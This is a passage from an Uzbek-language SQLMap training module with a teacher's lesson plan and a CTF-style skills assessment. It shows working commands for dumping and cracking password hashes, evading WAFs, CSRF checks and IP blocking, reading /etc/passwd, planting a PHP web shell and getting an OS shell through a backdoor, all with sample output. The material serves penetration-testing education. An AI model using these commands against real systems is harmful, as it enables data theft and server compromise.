| agent  | varchar(512) |
| id     | int(11)      |
+--------+--------------+
...
```

**Ma'lumot qidirish** — ko'p jadval va ustunli murakkab ma'lumotlar bazasi tuzilishi bilan ishlashda, biz `--search` variantidan foydalanib, qiziqtirgan ma'lumotlar bazasi, jadval va ustunlarni qidirishimiz mumkin. Bu variant bizga `LIKE` operatoridan foydalanib identifikator nomlarini qidirish imkonini beradi. Masalan, agar biz `user` kalit so'zini o'z ichiga olgan barcha jadval nomlarini qidirayotgan bo'lsak, SQLMap'ni quyidagicha ishga tushirishimiz mumkin:

```
sqlmap -u "http://www.example.com/?id=1" --search -T user
...SNIP...
[14:24:19] [INFO] searching tables LIKE 'user'
Database: testdb
[1 table]
+-----------------+
| users           |
+-----------------+
...
do you want to dump found table(s) entries? [Y/n]
```

Yuqoridagi misolda, biz bu qidiruv natijalariga asoslanib darhol bir nechta qiziqarli ma'lumot olish nishonlarini topa olamiz. Biz, shuningdek, ma'lum bir kalit so'z asosida barcha ustun nomlarini ham qidirib ko'rishimiz mumkin edi (masalan, `pass`):

```
sqlmap -u "http://www.example.com/?id=1" --search -C pass
...SNIP...
columns LIKE 'pass' were found in the following databases:
Database: owasp10
Table: accounts
[1 column]
+----------+------+
| Column   | Type |
+----------+------+
| password | text |
+----------+------+
...
```

### Parollarni sanash va kraklash (Cracking)

Parollarni o'z ichiga olgan jadvalni (masalan, `master.users`) aniqlagandan so'ng, biz uni oldin ko'rsatilgandek `-T` variantidan foydalanib olishimiz mumkin:

```
sqlmap -u "http://www.example.com/?id=1" --dump -D master -T users
...SNIP...
[14:31:41] [INFO] fetching columns for table 'users' in database 'master'
[14:31:41] [INFO] fetching entries for table 'users' in database 'master'
[14:31:41] [INFO] recognized possible password hashes in column 'password'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] N
do you want to crack them via a dictionary-based attack? [Y/n/q] Y
[14:31:41] [INFO] using hash method 'sha1_generic_passwd'
what dictionary do you want to use?
[1] default dictionary file '/usr/local/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
[2] custom dictionary file
[3] file with list of dictionary files
> 1
[14:31:41] [INFO] using default dictionary
do you want to use common password suffixes? (slow!) [y/N] N
[14:31:41] [INFO] starting dictionary-based cracking (sha1_generic_passwd)
[14:31:41] [INFO] starting 8 processes
[14:31:41] [INFO] cracked password '05adrian' for hash '70f361f8a1c9035a1d972a209ec5e8b726d1055e'
...SNIP...
```

Oldingi misolda ko'rishimiz mumkinki, SQLMap avtomatik parol xeshlarini kraklash imkoniyatiga ega. Ma'lum xesh formatiga o'xshash har qanday qiymatni olganda, SQLMap bizdan topilgan xeshlar ustida lug'at-asoslangan (dictionary-based) hujum o'tkazishni so'raydi.

Xeshlarni kraklash hujumlari foydalanuvchi kompyuteridagi yadrolar (cores) soniga asoslanib, ko'p-protsessli (multi-processing) tarzda bajariladi. Hozirda 31 xil xesh algoritmini kraklash uchun qo'llab-quvvatlash amalga oshirilgan, 1.4 million yozuvni o'z ichiga olgan lug'at bilan birga (yillar davomida ommaviy parol sizib chiqishlarida eng ko'p uchraydigan yozuvlar bilan tuzilgan). Shunday qilib, agar parol xeshi tasodifiy tanlanmagan bo'lsa, SQLMap uni avtomatik kraklashi ehtimoli yuqori.

### DB foydalanuvchilari parollarini sanash va kraklash

DB jadvallarida topilgan foydalanuvchi ma'lumotlaridan tashqari, biz ma'lumotlar bazasiga xos hisob ma'lumotlarini (masalan, ulanish hisob ma'lumotlari) o'z ichiga olgan tizim jadvallarining mazmunini ham "dump" qilishga urinishimiz mumkin. Butun jarayonni osonlashtirish uchun, SQLMap aynan shunday vazifa uchun mo'ljallangan maxsus `--passwords` kalitiga ega:

```
sqlmap -u "http://www.example.com/?id=1" --passwords --batch
...SNIP...
[14:25:20] [INFO] fetching database users password hashes
...
do you want to perform a dictionary-based attack against retrieved password hashes? [Y/n/q] Y
...
[14:25:26] [INFO] cracked password 'testpass' for user 'root'
database management system users password hashes:
[*] debian-sys-maint [1]:
    password hash: *6B2C58EABD91C1776DA223B088B601604F898847
[*] root [1]:
    password hash: *00E247AC5F9AF26AE0194B41E1E769DEE1429A29
    clear-text password: testpass
```

**Maslahat:** `--all` kaliti `--batch` kaliti bilan birgalikda, nishonning o'zida butun sanash jarayonini **avtomatik ravishda** bajaradi va butun sanash tafsilotlarini beradi. Bu asosan kirish mumkin bo'lgan **hamma narsa** olinishini anglatadi, bu potentsial ravishda juda uzoq vaqt davom etishi mumkin. Biz qiziqtirgan ma'lumotni chiqish fayllarida qo'lda topishimiz kerak bo'ladi.

---

## Veb-ilova himoyalarini aylanib o'tish

Ideal stsenariyda, nishon tomonida hech qanday himoya joylashtirilmagan bo'ladi, shunday qilib avtomatik eksplutatsiyaga to'sqinlik qilmaydi. Aks holda, bunday nishonga qarshi har qanday turdagi avtomatlashtirilgan vositani ishga tushirganda muammolarga duch kelishimiz mumkin. Shunga qaramay, SQLMap'ga ko'plab mexanizmlar o'rnatilgan, bu bizga bunday himoyalarni muvaffaqiyatli aylanib o'tishga yordam beradi.

### Anti-CSRF Token Bypass (Anti-CSRF tokenini aylanib o'tish)

Avtomatlashtirish vositalaridan foydalanishga qarshi himoyaning birinchi chiziqlaridan biri — barcha HTTP so'rovlariga, ayniqsa veb-forma to'ldirish natijasida yuzaga kelganlarga, anti-CSRF (ya'ni, Cross-Site Request Forgery) tokenlarini kiritish.

Eng oddiy ma'noda, bunday stsenariyda har bir HTTP so'rovi faqat foydalanuvchi haqiqatan sahifaga tashrif buyurgan va undan foydalangan taqdirdagina mavjud bo'ladigan (haqiqiy) token qiymatiga ega bo'lishi kerak. Asl g'oya zararli havolalar bilan bog'liq stsenariylarning oldini olish bo'lsa-da, bunda shunchaki bu havolalarni ochish bexabar login qilgan foydalanuvchilar uchun istalmagan oqibatlarga olib kelishi mumkin edi (masalan, administrator sahifalarini ochish va oldindan belgilangan hisob ma'lumotlari bilan yangi foydalanuvchi qo'shish), bu xavfsizlik xususiyati bilmasdan ilovalarni (istalmagan) avtomatlashtirishga qarshi ham mustahkamlab qo'ydi.

Shunga qaramay, SQLMap anti-CSRF himoyasini aylanib o'tishga yordam beradigan variantlarga ega. Ya'ni, eng muhim variant — `--csrf-token`. Token parametrining nomini belgilab (bu allaqachon berilgan so'rov ma'lumoti ichida mavjud bo'lishi kerak), SQLMap avtomatik ravishda nishon javob mazmunini tahlil qilishga va yangi token qiymatlarini qidirishga urinadi, shunday qilib keyingi so'rovda ulardan foydalanishi mumkin.

Bundan tashqari, foydalanuvchi `--csrf-token` orqali tokenning nomini aniq belgilamagan taqdirda ham, agar berilgan parametrlardan biri keng tarqalgan infikslardan birortasini (ya'ni, `csrf`, `xsrf`, `token`) o'z ichiga olsa, foydalanuvchidan uni keyingi so'rovlarda yangilashni so'rash so'raladi:

```
sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token"
...
POST parameter 'csrf-token' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] y
```

### Unique Value Bypass (Noyob qiymatni aylanib o'tish)

Ba'zi hollarda, veb-ilova oldindan belgilangan parametrlar ichida faqat noyob qiymatlar berilishini talab qilishi mumkin. Bunday mexanizm yuqorida tasvirlangan anti-CSRF texnikasiga o'xshash, faqat veb-sahifa mazmunini tahlil qilish zarurati yo'q. Shunday qilib, har bir so'rov oldindan belgilangan parametr uchun noyob qiymatga ega bo'lishini ta'minlash orqali, veb-ilova bir vaqtning o'zida avtomatlashtirish vositalarining ba'zilarini oldini olish bilan birga, CSRF urinishlarini osongina oldini olishi mumkin.

Buning uchun, yuborilishidan oldin tasodifiylashtirilishi kerak bo'lgan qiymatni o'z ichiga olgan parametr nomiga ishora qiluvchi `--randomize` varianti ishlatilishi kerak:

```
sqlmap -u "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch -v 5 | grep URI
URI: http://www.example.com:80/?id=1&rp=99954
URI: http://www.example.com:80/?id=1&rp=87216
URI: http://www.example.com:80/?id=9030&rp=36456
...
```

### Calculated Parameter Bypass (Hisoblangan parametrni aylanib o'tish)

Yana bir shunga o'xshash mexanizm — veb-ilova to'g'ri parametr qiymatini boshqa parametr qiymati(lari) asosida hisoblashni kutadigan holat. Ko'pincha, bir parametr qiymati boshqasining xesh-digestini (masalan, `h=MD5(id)`) o'z ichiga olishi kerak. Buni aylanib o'tish uchun, `--eval` varianti ishlatilishi kerak, bu yerda so'rov nishonga yuborilishidan oldin haqiqiy Python kodi baholanadi:

```
sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id).hexdigest()" --batch -v 5 | grep URI
```

### IP manzilini yashirish

Agar biz IP manzilimizni yashirmoqchi bo'lsak, yoki ma'lum veb-ilovada joriy IP manzilimizni qora ro'yxatga oluvchi himoya mexanizmi bo'lsa, biz proxy yoki Tor anonimlik tarmog'idan foydalanishga urinishimiz mumkin. Proxy `--proxy` varianti bilan belgilanishi mumkin (masalan, `--proxy="socks4://177.39.187.70:33283"`), bu yerda ishlaydigan proxy qo'shilishi kerak.

Bundan tashqari, agar bizda proxylar ro'yxati bo'lsa, biz ularni SQLMap'ga `--proxy-file` varianti bilan berishimiz mumkin. Shunday qilib, SQLMap ro'yxat bo'yicha ketma-ket o'tadi va har qanday muammo bo'lsa (masalan, IP manzilini qora ro'yxatga olish), u joriy nuqtadan ro'yxatdagi keyingisiga o'tkazib yuboradi. Boshqa variant — osongina ishlatiladigan anonimlashtirish beruvchi Tor tarmog'idan foydalanish, bu yerda bizning IP manzilimiz Tor chiqish tugunlarining katta ro'yxatidan istalgan joyda paydo bo'lishi mumkin. Lokal mashinada to'g'ri o'rnatilgan bo'lsa, lokal 9050 yoki 9150 portida `SOCKS4` proxy xizmati bo'lishi kerak.

`--tor` kalitidan foydalanib, SQLMap avtomatik ravishda lokal portni topib, uni tegishli tarzda ishlatadi.

Agar istalmagan xatti-harakatning oldini olish uchun Tor to'g'ri ishlatilayotganiga ishonch hosil qilmoqchi bo'lsak, biz `--check-tor` kalitidan foydalanishimiz mumkin. Bunday hollarda, SQLMap `https://check.torproject.org/` ga ulanadi va javobni kutilgan natija uchun tekshiradi (ya'ni, ichida `Congratulations` paydo bo'lishi).

### WAF'ni aylanib o'tish

Har safar SQLMap'ni ishga tushirganimizda, dastlabki testlarning bir qismi sifatida, SQLMap WAF (Web Application Firewall) mavjudligini tekshirish uchun mavjud bo'lmagan parametr nomidan (masalan, `?pfov=...`) foydalanib oldindan belgilangan zararli ko'rinadigan payloadni yuboradi. Foydalanuvchi va nishon o'rtasida har qanday himoya mavjud bo'lsa, asl javob bilan solishtirganda sezilarli o'zgarish bo'ladi.

Masalan, eng mashhur WAF yechimlaridan biri (ModSecurity) joriy etilgan bo'lsa, bunday so'rovdan keyin `406 - Not Acceptable` javobi bo'lishi kerak.

Musbat aniqlash holatida, haqiqiy himoya mexanizmini aniqlash uchun, SQLMap uchinchi tomon kutubxonasi `identYwaf`dan foydalanadi, bu 80 xil WAF yechimlarining imzolarini o'z ichiga oladi. Agar bu evristik testni butunlay o'tkazib yubormoqchi bo'lsak (ya'ni, kamroq shovqin ishlab chiqarish uchun), biz `--skip-waf` kalitidan foydalanishimiz mumkin.

### User-agent'ni qora ro'yxatga olishni aylanib o'tish

SQLMap'ni ishga tushirishda darhol muammolar yuzaga kelsa (masalan, boshidanoq HTTP xato kodi 5XX), o'ylab ko'rishimiz kerak bo'lgan birinchi narsalardan biri — SQLMap tomonidan ishlatiladigan standart user-agent'ning qora ro'yxatga olingan bo'lishi mumkinligi (masalan, `User-agent: sqlmap/1.4.9 (http://sqlmap.org)`).

Buni `--random-agent` kaliti bilan aylanib o'tish juda oddiy, bu standart user-agent'ni brauzerlar tomonidan ishlatiladigan qiymatlarning katta hovuzidan tasodifiy tanlangan qiymat bilan almashtiradi.

> **Izoh:** Agar bajarilish davomida biror himoya shakli aniqlansa, biz nishonda boshqa xavfsizlik mexanizmlari bilan ham muammolarni kutishimiz mumkin. Buning asosiy sababi — bunday himoyalarning uzluksiz rivojlanishi va yangi yaxshilanishlar, bu hujumchilar uchun tobora kichikroq manyovr maydonini qoldiradi.

### Tamper skriptlari

Nihoyat, SQLMap'da WAF/IPS yechimlarini aylanib o'tish uchun joriy etilgan eng mashhur mexanizmlardan biri — "tamper" skriptlari deb ataladi. Tamper skriptlari — bu so'rovlarni nishonga yuborilishidan oldin o'zgartirish uchun yozilgan maxsus (Python) skriptlar turi, ko'pchilik hollarda ma'lum himoyani aylanib o'tish uchun.

Masalan, eng mashhur tamper skriptlaridan biri — katta-kichik operatorini (`>`) `NOT BETWEEN 0 AND #` bilan, va teng operatorini (`=`) `BETWEEN # AND #` bilan almashtirish. Shu tariqa, ko'plab ibtidoiy himoya mexanizmlari (asosan XSS hujumlarining oldini olishga yo'naltirilgan) osongina aylanib o'tiladi, hech bo'lmaganda SQLi maqsadlari uchun.

Tamper skriptlari `--tamper` varianti ichida bir-biridan keyin zanjirlanishi mumkin (masalan, `--tamper=between,randomcase`), bu yerda ular oldindan belgilangan ustuvorlik (priority) asosida ishga tushiriladi. Ustuvorlik har qanday istalmagan xatti-harakatning oldini olish uchun oldindan belgilangan, chunki ba'zi skriptlar payloadlarni ularning SQL sintaksisini o'zgartirib o'zgartiradi (masalan, `ifnull2ifisnull`). Boshqa tomondan, ba'zi tamper skriptlari ichki mazmun haqida qayg'urmaydi (masalan, `appendnullbyte`).

Tamper skriptlari so'rovning istalgan qismini o'zgartirishi mumkin, garchi ko'pchiligi payload mazmunini o'zgartirsa ham. Eng e'tiborli tamper skriptlari quyidagilar:

| Tamper-skript | Tavsif |
|---|---|
| `0eunion` | `UNION`ning barcha ko'rinishlarini `e0UNION` bilan almashtiradi |
| `base64encode` | Berilgan payloaddagi barcha belgilarni Base64-kodlaydi |
| `between` | Katta-kichik operatorini (`>`) `NOT BETWEEN 0 AND #` bilan, teng operatorini (`=`) `BETWEEN # AND #` bilan almashtiradi |
| `commalesslimit` | (MySQL) `LIMIT M, N` ko'rinishini `LIMIT N OFFSET M` muqobiliga almashtiradi |
| `equaltolike` | Teng (`=`) operatorining barcha ko'rinishlarini `LIKE` muqobiliga almashtiradi |
| `halfversionedmorekeywords` | Har bir kalit so'z oldiga (MySQL) versiyali izoh qo'shadi |
| `modsecurityversioned` | Butun so'rovni (MySQL) versiyali izoh bilan o'raydi |
| `modsecurityzeroversioned` | Butun so'rovni (MySQL) nol-versiyali izoh bilan o'raydi |
| `percentage` | Har bir belgi oldiga foiz belgisini (`%`) qo'shadi (masalan, `SELECT -> %S%E%L%E%C%T`) |
| `plus2concat` | Plus operatorini (`+`) (MsSQL) `CONCAT()` funksiyasi muqobiliga almashtiradi |
| `randomcase` | Har bir kalit so'z belgisini tasodifiy registr qiymati bilan almashtiradi (masalan, `SELECT -> SEleCt`) |
| `space2comment` | Bo'sh joy belgisini (` `) `/**/` izohlari bilan almashtiradi |
| `space2dash` | Bo'sh joy belgisini (` `) tasodifiy satr va yangi qator (`\n`) bilan kuzatiladigan chiziqcha izohi (`--`) bilan almashtiradi |
| `space2hash` | (MySQL) bo'sh joy belgisining (` `) ko'rinishlarini tasodifiy satr va yangi qator (`\n`) bilan kuzatiladigan funt belgisi (`#`) bilan almashtiradi |
| `space2mssqlblank` | (MsSQL) bo'sh joy belgisining (` `) ko'rinishlarini muqobil belgilarning haqiqiy to'plamidan tasodifiy bo'sh belgi bilan almashtiradi |
| `space2plus` | Bo'sh joy belgisini (` `) plus (`+`) bilan almashtiradi |
| `space2randomblank` | Bo'sh joy belgisini (` `) muqobil belgilarning haqiqiy to'plamidan tasodifiy bo'sh belgi bilan almashtiradi |
| `symboliclogical` | `AND` va `OR` mantiqiy operatorlarini ularning ramziy muqobillari (`&&` va `\|\|`) bilan almashtiradi |
| `versionedkeywords` | Har bir funksiya-bo'lmagan kalit so'zni (MySQL) versiyali izoh bilan o'raydi |
| `versionedmorekeywords` | Har bir kalit so'zni (MySQL) versiyali izoh bilan o'raydi |

Joriy etilgan barcha tamper skriptlarining to'liq ro'yxatini, yuqoridagidek tavsif bilan, `--list-tampers` kaliti orqali olish mumkin. Biz, shuningdek, har qanday maxsus hujum turi uchun (masalan, ikkinchi tartibli/second-order SQLi) o'zimizning maxsus Tamper skriptlarimizni ishlab chiqishimiz mumkin.

### Boshqa aylanib o'tish usullari

Boshqa himoyani aylanib o'tish mexanizmlaridan tashqari, yana ikkitasi eslatib o'tilishi kerak. Birinchisi — `--chunked` kaliti bilan yoqiladigan **Chunked** uzatish kodlash (transfer encoding), bu POST so'rovining tanasini "chunk" (bo'lak)lar deb ataladigan qismlarga bo'ladi. Qora ro'yxatga olingan SQL kalit so'zlari bo'laklar o'rtasida shunday taqsimlanadiki, ularni o'z ichiga olgan so'rov sezilmay o'tib ketishi mumkin.

Boshqa aylanib o'tish mexanizmi — **HTTP parameter pollution (HPP)**, bu yerda payloadlar `--chunked` holatidagiga o'xshash tarzda, bir xil nomli, lekin turli qiymatli parametrlar o'rtasida bo'linadi (masalan, `?id=1&id=UNION&id=SELECT&id=username,password&id=FROM&id=users...`), bu qiymatlar nishon platforma (masalan, ASP) tomonidan qo'llab-quvvatlansa, birlashtiriladi.

---

## OS eksplutatsiyasi

SQLMap SQL in'ektsiyasidan foydalanib, DBMS'dan tashqari lokal tizimdan fayllarni o'qish va yozish imkoniyatiga ega. Agar bizda to'g'ri huquqlar bo'lsa, SQLMap bizga masofaviy xostda to'g'ridan-to'g'ri komanda bajarish imkonini berishga ham urinishi mumkin.

### Fayl o'qish/yozish

SQL in'ektsiya zaifligi orqali OS eksplutatsiyasining birinchi qismi — xosting serveridagi ma'lumotlarni o'qish va yozish. Ma'lumot o'qish ma'lumot yozishdan ancha keng tarqalgan, chunki yozish zamonaviy DBMS'larda qat'iy taqiqlangan, chunki u tizim eksplutatsiyasiga olib kelishi mumkin, buni keyinroq ko'ramiz.

Masalan, MySQL'da lokal fayllarni o'qish uchun, DB foydalanuvchisi faylning mazmunini jadvalga yuklab, keyin o'sha jadvalni o'qiy olishi uchun `LOAD DATA` va `INSERT` huquqiga ega bo'lishi kerak. Bunday komandaning misoli:

```sql
LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE passwd;
```

Ma'lumot o'qish uchun ma'lumotlar bazasi administratori (DBA) huquqlariga ega bo'lishimiz shart emas bo'lsa-da, bu zamonaviy DBMS'larda tobora ko'proq tarqalmoqda. Xuddi shu narsa boshqa keng tarqalgan ma'lumotlar bazalariga ham tatbiq etiladi. Shunga qaramay, agar bizda DBA huquqlari bo'lsa, fayl-o'qish huquqlariga ega bo'lishimiz ehtimoli ancha yuqori.

### DBA huquqlarini tekshirish

SQLMap bilan DBA huquqlariga ega yoki yo'qligimizni tekshirish uchun, biz `--is-dba` variantidan foydalanishimiz mumkin:

```
sqlmap -u "http://www.example.com/case1.php?id=1" --is-dba
...SNIP...
current user is DBA: False
```

Ko'rib turganimizdek, agar buni oldingi mashqlardan birida sinab ko'rsak, biz `current user is DBA: False` natijasini olamiz, bu DBA kirishimiz yo'qligini anglatadi. Agar SQLMap yordamida faylni o'qishga urinib ko'rsak, biz quyidagiga o'xshash natija olamiz:

```
[17:31:43] [INFO] fetching file: '/etc/passwd'
[17:31:43] [ERROR] no data retrieved
```

OS eksplutatsiyasini sinab ko'rish uchun, keling, bo'lim oxiridagi savollarda ko'rinib turganidek, bizda DBA huquqlari bo'lgan mashqni sinab ko'ramiz:

```
sqlmap -u "http://www.example.com/?id=1" --is-dba
...SNIP...
current user is DBA: True
```

Bu safar `current user is DBA: True` natijasini olishimizni ko'ramiz, bu bizda lokal fayllarni o'qish huquqi bo'lishi mumkinligini anglatadi.

### Lokal fayllarni o'qish

Yuqoridagi qatorni SQLi orqali qo'lda in'ektsiya qilish o'rniga, SQLMap `--file-read` varianti bilan lokal fayllarni o'qishni nisbatan osonlashtiradi:

```
sqlmap -u "http://www.example.com/?id=1" --file-read "/etc/passwd"
...SNIP...
[17:40:01] [INFO] fetching file: '/etc/passwd'
...
do you want confirmation that the remote file '/etc/passwd' has been successfully downloaded from the back-end DBMS file system? [Y/n] y
[17:40:14] [INFO] the local file '~/.sqlmap/output/www.example.com/files/_etc_passwd' and the remote file '/etc/passwd' have the same size (982 B)
files saved to [1]:
[*] ~/.sqlmap/output/www.example.com/files/_etc_passwd (same file)
[*] ending @ 17:40:14 /2020-11-19/
```

Ko'rib turganimizdek, SQLMap fayllar lokal faylga saqlandi deydi. Mazmunini ko'rish uchun lokal faylni `cat` qilishimiz mumkin:

```
cat ~/.sqlmap/output/www.example.com/files/_etc_passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...SNIP...
```

Biz masofaviy faylni muvaffaqiyatli oldik.

### Lokal fayllarni yozish

Fayllarni xosting serveriga yozishga kelsak, bu zamonaviy DBMS'larda ancha cheklangan bo'lib qoladi, chunki buni masofaviy serverga Web Shell yozish uchun ishlatishimiz mumkin, demak kod bajarish va serverni egallab olish imkoniga ega bo'lamiz.

Shuning uchun, zamonaviy DBMS'lar standart holatda fayl-yozishni o'chirib qo'yadi va DBA'larga fayl yozish imkoniyatiga ega bo'lishlari uchun ma'lum huquqlar kerak bo'ladi. Masalan, MySQL'da, `INTO OUTFILE` SQL so'rovidan foydalanib lokal fayllarga ma'lumot yozishga ruxsat berish uchun `--secure-file-priv` konfiguratsiyasi qo'lda o'chirilishi kerak, bundan tashqari xost serverida kerakli papkaga yozish huquqi kabi har qanday lokal kirish ham kerak.

Shunga qaramay, ko'plab veb-ilovalar DBMS'lar fayllarga ma'lumot yoza olishini talab qiladi, shuning uchun masofaviy serverga fayllarni yoza olish-olmasligini tekshirish qiymatga ega. SQLMap bilan buni qilish uchun, biz `--file-write` va `--file-dest` variantlaridan foydalanishimiz mumkin. Avval, oddiy PHP veb-shellni tayyorlab, uni `shell.php` fayliga yozamiz:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

Endi, bu faylni masofaviy serverga, Apache uchun standart server webroot bo'lgan `/var/www/html/` papkasiga yozishga harakat qilamiz. Agar server webrootini bilmasak, SQLMap buni qanday avtomatik topishini ko'ramiz.

```
sqlmap -u "http://www.example.com/?id=1" --file-write "shell.php" --file-dest "/var/www/html/shell.php"
...SNIP...
do you want confirmation that the local file 'shell.php' has been successfully written on the back-end DBMS file system ('/var/www/html/shell.php')? [Y/n] y
[17:54:28] [INFO] the local file 'shell.php' and the remote file '/var/www/html/shell.php' have the same size (31 B)
```

SQLMap fayl haqiqatan ham yozilganini tasdiqlaganini ko'ramiz. Endi, masofaviy PHP shellga kirishga va namuna komandani bajarishga urinishimiz mumkin:

```
curl http://www.example.com/shell.php?cmd=ls+-la
total 148
drwxrwxrwt 1 www-data www-data   4096 Nov 19 17:54 .
drwxr-xr-x 1 www-data www-data   4096 Nov 19 08:15 ..
-rw-rw-rw- 1 mysql    mysql       188 Nov 19 07:39 basic.php
...SNIP...
```

Bizning PHP shellimiz masofaviy serverga haqiqatan ham yozilganini va host server ustida komanda bajarish imkoniyatiga ega ekanligimizni ko'ramiz.

### OS komandalarini bajarish

Endi biz masofaviy shell yozib, kod bajarishga erisha olishimizni tasdiqladik, biz SQLMap'ning qo'lda masofaviy shell yozmasdan oson OS shell berish qobiliyatini sinab ko'rishimiz mumkin. SQLMap SQL in'ektsiya zaifliklari orqali masofaviy shellga erishish uchun turli texnikalardan foydalanadi, masalan masofaviy shellni yozish (biz hozir qilgandek), komandalarni bajaradigan va natijani oladigan SQL funksiyalarini yozish, yoki hatto Microsoft SQL Server'dagi `xp_cmdshell` kabi to'g'ridan-to'g'ri OS komandasini bajaradigan ba'zi SQL so'rovlaridan foydalanish. SQLMap bilan OS shell olish uchun, biz `--os-shell` variantidan foydalanishimiz mumkin, quyidagicha:

```
sqlmap -u "http://www.example.com/?id=1" --os-shell
...SNIP...
[18:02:39] [INFO] calling Linux OS shell. To quit type 'x' or 'q' and press ENTER
os-shell> ls -la
do you want to retrieve the command standard output? [Y/n/a] a
[18:02:45] [WARNING] something went wrong with full UNION technique (could be because of limitation on retrieved number of entries). Falling back to partial UNION technique
No output
```

SQLMap OS shell olish uchun standart holatda UNION texnikasiga o'tganini, lekin oxir-oqibat bizga hech qanday natija (`No output`) bermaganini ko'ramiz. Shunday qilib, biz allaqachon bir nechta SQL in'ektsiya zaifliklari turlari borligini bilganimiz uchun, to'g'ridan-to'g'ri natija berish ehtimoli yuqoriroq bo'lgan boshqa texnikani, masalan Error-based SQL Injection'ni sinab ko'raylik, uni `--technique=E` bilan belgilashimiz mumkin:

```
sqlmap -u "http://www.example.com/?id=1" --os-shell --technique=E
...SNIP...
[18:02:37] [INFO] creating UDF 'sys_exec' from the binary UDF file
[18:02:38] [INFO] creating UDF 'sys_eval' from the binary UDF file
[18:02:39] [INFO] going to use injected user-defined functions 'sys_eval' and 'sys_exec' for operating system command execution
[18:02:39] [INFO] calling Linux OS shell. To quit type 'x' or 'q' and press ENTER
...
which web application language does the web server support?
[1] ASP
[2] ASPX
[3] JSP
[4] PHP (default)
> 4
do you want sqlmap to further try to provoke the full path disclosure? [Y/n] y
[18:06:07] [WARNING] unable to automatically retrieve the web server document root
what do you want to use for writable directory?
[1] common location(s) ('/var/www/, /var/www/html, /var/www/htdocs, /usr/local/apache2/htdocs, /usr/local/www/data, /var/apache2/htdocs, /var/www/nginx-default, /srv/www/htdocs') (default)
[2] custom location(s)
[3] custom directory list file
[4] brute force search
> 1
[18:06:09] [INFO] trying to upload the file stager on '/var/www/' via LIMIT 'LINES TERMINATED BY' method
[18:06:09] [WARNING] potential permission problems detected ('Permission denied')
[18:06:10] [WARNING] unable to upload the file stager on '/var/www/'
[18:06:10] [INFO] trying to upload the file stager on '/var/www/html/' via LIMIT 'LINES TERMINATED BY' method
[18:06:11] [INFO] the file stager has been successfully uploaded on '/var/www/html/' - http://www.example.com/tmpumgzr.php
[18:06:11] [INFO] the backdoor has been successfully uploaded on '/var/www/html/' - http://www.example.com/tmpbznbe.php
[18:06:11] [INFO] calling OS shell. To quit type 'x' or 'q' and press ENTER
os-shell> ls -la
do you want to retrieve the command standard output? [Y/n/a] a
command standard output:
---
total 156
drwxrwxrwt 1 www-data www-data   4096 Nov 19 18:06 .
...SNIP...
```

Ko'rib turganimizdek, bu safar SQLMap bizni muvaffaqiyatli oson interaktiv masofaviy shellga tushirdi, bu SQLi orqali bizga oson masofaviy kod bajarish imkonini beradi.

> **Izoh:** SQLMap bizdan avval bu masofaviy serverda ishlatiladigan til turini so'radi, biz buni PHP ekanligini bilamiz. Keyin u bizdan server web root papkasini so'radi, va biz SQLMap'dan uni avtomatik ravishda "common location(s)" (keng tarqalgan joylashuvlar) yordamida topishni so'radik. Bu variantlarning ikkalasi ham standart variantlar bo'lib, agar biz SQLMap'ga `--batch` variantini qo'shsak, avtomatik ravishda tanlangan bo'lar edi.

Shu bilan, biz SQLMap'ning barcha asosiy funksionalligini qamrab oldik.

---

## Skills Assessment (ko'nikma baholash)

Sizga asosiy himoya mexanizmlariga ega veb-ilovaga kirish huquqi berilgan. Shu modulda o'rganilgan ko'nikmalardan foydalanib, SQLMap yordamida SQLi zaifligini toping va unga mos ravishda eksplutatsiya qiling. Modulni yakunlash uchun, flagni toping va shu yerda topshiring.

---

## O'QITUVCHI UCHUN QISQA DARS REJASI (5-kun, SQLMap)

1. **Nazariya (15 daq):** SQLMap nima, qaysi SQLi turlarini (B/E/U/S/T/Q + OOB) qo'llab-quvvatlaydi — har birini bitta jumla bilan tushuntirish (yuqoridagi "Qo'llab-quvvatlanadigan SQL in'ektsiya turlari" bo'limi).
2. **Birinchi ishga tushirish (10 daq):** `sqlmap -u "<URL>?id=1" --batch` — chiqishni o'qish, log xabarlarini tushuntirish (URL stable, dynamic, injectable, vulnerable, injection point).
3. **So'rovni sozlash (15 daq):** `--data`, `-r req.txt`, `--cookie`, `-p`, `*` belgisi — Burp'dan so'rov olib, faylga saqlab, `-r` bilan ishlatish amaliyoti.
4. **Enumeration (20 daq):** `--banner --current-user --current-db --is-dba` → `--tables -D` → `--dump -T -D` → `-C` ustunlar → `--where` → `--search`.
5. **Himoyani aylanib o'tish (10 daq):** `--random-agent`, `--tamper`, `--csrf-token`, `--proxy` — nega va qachon kerak.
6. **OS eksplutatsiya (10 daq, agar DBA bo'lsa):** `--is-dba` → `--file-read` → `--file-write --file-dest` → `--os-shell`.
7. **Amaliyot:** talabalar o'z CTF-Lab yoki PortSwigger lab'ida SQLMap'ni ishlatib ko'rsin — avval qo'lda (`#27`/`#29`/`#30` kabi) topilgan in'ektsiya nuqtasiga SQLMap'ni yo'naltirib, natijani solishtirish foydali (qo'lda topgan narsani SQLMap avtomatik qanday tezroq/ko'proq ma'lumot bilan tasdiqlaydi).
